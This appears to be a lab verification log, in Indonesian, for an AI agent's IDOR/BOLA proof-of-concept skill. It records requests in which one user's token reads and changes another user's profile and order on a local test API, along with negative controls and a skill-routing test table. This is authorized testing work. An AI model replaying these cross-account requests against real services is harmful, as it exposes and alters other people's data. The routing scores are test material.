# Verifikasi — keluaran asli

Lab: `idor-lab` (`node:20-alpine`), `127.0.0.1:8893`, tanggal 2026-12-19T22:20:56Z.
Log mentah penuh: `~/.hermes/labs/idor-lab/bukti-lab.log` (disalin ke `sources/bukti-lab.log`).
Token A = `tok-alice-111` (viewer 1), token B = `tok-budi-222` (viewer 2).

Bukti inti — A membaca dan mengubah resource B:

```
$ A GET /api/users/2/profile -> {"viewer":1,"profile":{"id":2,"username":"budi","name":"Budi Santoso","email":"budi@lab.local","role":"customer","balance":8750000,"nik":"3201010101910002"}} [200]
$ A GET /api/orders/1002 -> {"viewer":1,"order":{"id":1002,"owner":2,"item":"Headset Studio Pro","qty":1,"total":1450000,"status":"packing","address":"Jl. Kenanga 17, Jakarta"},"owner_is_viewer":false} [200]
$ A PUT /api/users/2/profile {"name":"Budi Santoso (diubah Alice)"} -> {"viewer":1,"updated":{"id":2,...,"name":"Budi Santoso (diubah Alice)",...}} [200]
```

Persistensi dibuktikan dari sisi korban (B), bukan dari respons penyerang:

```
$ A PUT /api/orders/1002 {"status":"cancelled"} -> {"viewer":1,"updated":{...,"status":"cancelled",...}} [200]
$ B GET /api/users/2/profile -> {"viewer":2,...,"name":"Budi Santoso (diubah Alice)",...} [200]
$ B GET /api/orders/1002 -> {"viewer":2,...,"status":"cancelled",...} [200]
```

Kontrol negatif (tiga lapis, semua sesuai harapan):

```
$ tanpa token  GET /api/users/2/profile -> {"error":"missing_token","hint":"Authorization: Bearer <token>"} [401]
$ tanpa token  GET /api/orders/1002    -> {"error":"missing_token",...} [401]
$ token A, id 99   GET /api/users/99/profile -> {"error":"user_not_found","id":99} [404]
$ token A, id 9999 GET /api/orders/9999 -> {"error":"order_not_found","id":9999} [404]
$ token palsu  GET /api/users/2/profile -> {"error":"invalid_token"} [401]
```

Pembanding endpoint yang benar: `/api/me` mengembalikan `viewer:1` + profil alice untuk token A dan
`viewer:2` + profil budi untuk token B — jadi kebocoran murni di `{id}` path, bukan auth rusak.

Bentuk kesalahan: cek `Authorization` ada dan token dikenal (`auth()`), lalu `USERS[id]`/`ORDERS[id]`
dipakai langsung tanpa `owner === uid`.

Cara ulang: `references/lab-idorlab.md` lalu langkah 1–9 di SKILL.md.

## Uji tembak (routing)

`hermes -z "Sebutkan HANYA nama skill: <prompt>"`, 2026-12-19.

| pemicu | hasil |
|---|---|
| `/api/orders/1002` terbaca pakai token akun lain | `hx-poc-idor-bola` |
| ganti id user tetap 200 padahal bukan akun saya | `hx-poc-idor-bola` |
| buktikan BOLA: token A PUT data B | `hx-poc-idor-bola` |
| API cuma cek token ada, tidak cek pemilik | `hx-poc-idor-bola` |
| `/api/users/{id}/profile`, buktikan IDOR baca+ubah | `hx-poc-idor-bola` |

Mirip (harus **tidak** memilih skill ini): JWT alg none → `hx-poc-jwt-bypass`; upload lolos
validasi → `hx-poc-bypass-validasi-upload`; SSRF callback → `hx-ssrf-poc`.
Skor **5/5 · 0/3**.
